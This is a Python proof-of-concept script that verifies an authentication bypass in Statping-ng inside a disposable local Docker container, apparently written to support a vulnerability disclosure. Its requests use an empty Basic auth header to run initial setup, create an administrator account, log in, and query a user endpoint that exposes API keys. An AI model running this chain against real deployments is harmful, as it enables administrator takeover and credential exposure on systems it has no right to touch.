#!/usr/bin/env python3
import argparse
import base64
import datetime
import json
import pathlib
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

BASIC_USER = "basicadmin"
BASIC_PASSWORD = "BasicAuthLab-Only!2026"
ADMIN_USER = "spnew01admin"
ADMIN_PASSWORD = "SPNew01-Lab-Only!2026"
EMPTY_AUTH = "Basic Og=="
SECRET_FIELDS = {"password", "token", "api_key", "api_secret", "secret_key"}


def scrub(value):
    if isinstance(value, dict):
        return {k: ("<REDACTED>" if k.lower() in SECRET_FIELDS and v else scrub(v))
                for k, v in value.items()}
    if isinstance(value, list):
        return [scrub(v) for v in value]
    return value


def command(*args):
    return subprocess.check_output(args, text=True, stderr=subprocess.STDOUT).strip()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--image", default="mine/statping-ng:local")
    parser.add_argument("--output", default="evidence")
    args = parser.parse_args()
    output = pathlib.Path(args.output).resolve()
    output.mkdir(parents=True, exist_ok=True)
    name = "sp-new-01-verify-" + uuid.uuid4().hex[:12]
    result = {"candidate": "SP-NEW-01", "started_utc": datetime.datetime.now(
        datetime.timezone.utc).isoformat(), "image": args.image,
        "container": name, "checks": {}, "result": "NOT_COMPLETED"}
    environment = {"AUTH_USERNAME": BASIC_USER, "AUTH_PASSWORD": BASIC_PASSWORD,
                   "GO_ENV": "production", "SAMPLE_DATA": "false",
                   "ALLOW_REPORTS": "false", "DISABLE_COLORS": "true",
                   "BASE_PATH": "", "STATPING_DIR": "/app", "PORT": "8080"}
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect())
    base = None
    created = False

    def request(label, path, authorization=None, form=None, cookie=None):
        headers = {}
        if authorization:
            headers["Authorization"] = authorization
        if cookie:
            headers["Cookie"] = cookie
        data = None
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = urllib.request.Request(base + path, data=data, headers=headers)
        try:
            response = opener.open(req, timeout=30)
        except urllib.error.HTTPError as error:
            response = error
        with response:
            status = response.code
            response_headers = list(response.headers.items())
            raw = response.read().decode("utf-8", errors="replace")
        try:
            body = json.loads(raw)
            saved_body = json.dumps(scrub(body), indent=2, ensure_ascii=False)
        except json.JSONDecodeError:
            body = None
            saved_body = raw
        lines = ["# Synthetic disposable-lab request; credentials are test values.",
                 f"{req.get_method()} {path} HTTP/1.1", "Host: " + base.split("//")[1]]
        for key, value in headers.items():
            lines.append(key + ": " + ("<REDACTED>" if key == "Cookie" else value))
        if data is not None:
            lines += ["", data.decode()]
        lines += ["", f"HTTP/1.1 {status}"]
        for key, value in response_headers:
            lines.append(key + ": " + ("<REDACTED>" if key.lower() == "set-cookie" else value))
        lines += ["", saved_body, ""]
        (output / (label + ".txt")).write_text("\n".join(lines), encoding="utf-8")
        result["checks"][label] = {"method": req.get_method(), "path": path,
                                   "http_status": status, "cookie_supplied": bool(cookie)}
        print(label + ": HTTP " + str(status), flush=True)
        return status, body, response_headers

    def expect(condition, description):
        if not condition:
            raise RuntimeError(description)

    try:
        run_args = ["docker", "run", "-d", "--name", name, "--no-healthcheck",
                    "--memory", "256m", "--cpus", "1", "-p", "127.0.0.1::8080"]
        for key, value in environment.items():
            run_args += ["-e", key + "=" + value]
        run_args.append(args.image)
        result["container_id"] = command(*run_args)
        created = True
        result["image_id"] = command("docker", "inspect", name, "--format", "{{.Image}}")
        result["version"] = command("docker", "exec", name, "statping", "version")
        result["test_environment"] = environment
        binding = command("docker", "port", name, "8080/tcp").splitlines()[0]
        base = "http://" + binding
        result["base_url"] = base
        for _ in range(100):
            try:
                with opener.open(base + "/health", timeout=1):
                    break
            except urllib.error.HTTPError:
                break  # Expected 401 means the HTTP server is ready.
            except (urllib.error.URLError, TimeoutError, ConnectionError):
                time.sleep(0.2)
        else:
            raise RuntimeError("HTTP server did not become ready")

        correct = "Basic " + base64.b64encode((BASIC_USER + ":" + BASIC_PASSWORD).encode()).decode()
        wrong = "Basic " + base64.b64encode(b"wrong:wrong").decode()
        expect(request("01_no_credentials", "/health")[0] == 401, "No credentials were accepted")
        expect(request("02_configured_credentials", "/health", correct)[0] == 401,
               "Configured credentials did not show the vulnerable behavior")
        expect(request("03_wrong_credentials", "/health", wrong)[0] == 401,
               "Wrong nonempty credentials were accepted")
        status, body, _ = request("04_empty_credentials", "/health", EMPTY_AUTH)
        expect(status == 200 and body.get("setup") is False, "Empty credentials did not reach fresh instance")
        request("05_root_redirect", "/", EMPTY_AUTH)

        form = {"project": "SP-NEW-01 disposable verification", "description": "Lab only",
                "domain": base, "username": ADMIN_USER, "password": ADMIN_PASSWORD,
                "email": "sp-new-01@example.invalid", "db_connection": "sqlite",
                "language": "en", "send_reports": "false", "newsletter": "false"}
        expect(request("06_setup_without_credentials", "/api/setup", form=form)[0] == 401,
               "Setup without Basic credentials unexpectedly succeeded")
        status, body, _ = request("07_setup_with_empty_credentials", "/api/setup", EMPTY_AUTH, form)
        expect(status == 200 and body.get("message") == "success", "Setup did not complete")
        status, body, _ = request("08_initialized_health", "/health", EMPTY_AUTH)
        expect(status == 200 and body.get("setup") is True, "Instance did not become initialized")
        expect(request("09_admin_route_without_app_session", "/api/users/1", EMPTY_AUTH)[0] == 401,
               "Application authentication control did not reject a sessionless request")

        # The account just created by setup is used, not any leaked API key.
        status, body, headers = request("10_created_admin_login", "/api/login", EMPTY_AUTH,
                                       {"username": ADMIN_USER, "password": ADMIN_PASSWORD})
        expect(status == 200 and body.get("admin") is True and bool(body.get("token")),
               "Created account did not authenticate as administrator")
        cookies = [v.split(";", 1)[0] for k, v in headers if k.lower() == "set-cookie"]
        cookie = next((v for v in cookies if v.startswith("statping_auth=")),
                      "statping_auth=" + body["token"])
        status, body, _ = request("11_admin_route_with_created_admin_session", "/api/users/1",
                                  EMPTY_AUTH, cookie=cookie)
        expect(status == 200 and body.get("username") == ADMIN_USER and body.get("admin") is True,
               "New administrator could not access the protected endpoint")

        # Supplemental, already-public issue; not needed for the takeover proof.
        status, body, _ = request("12_known_users_disclosure_chain", "/api/users", EMPTY_AUTH)
        result["known_users_disclosure_observed"] = bool(status == 200 and isinstance(body, list)
                                                        and any(u.get("api_key") for u in body))
        result["result"] = "VULNERABLE"
        result["takeover_depends_on_users_disclosure"] = False
    except Exception as error:
        result["result"] = "FAILED"
        result["error"] = str(error)
        raise
    finally:
        if created:
            removal = subprocess.run(["docker", "rm", "-f", "-v", name], capture_output=True, text=True)
            result["cleanup_succeeded"] = removal.returncode == 0
        result["finished_utc"] = datetime.datetime.now(datetime.timezone.utc).isoformat()
        (output / "verification_summary.json").write_text(json.dumps(result, indent=2) + "\n",
                                                          encoding="utf-8")
        print("RESULT=" + result["result"], flush=True)


if __name__ == "__main__":
    main()
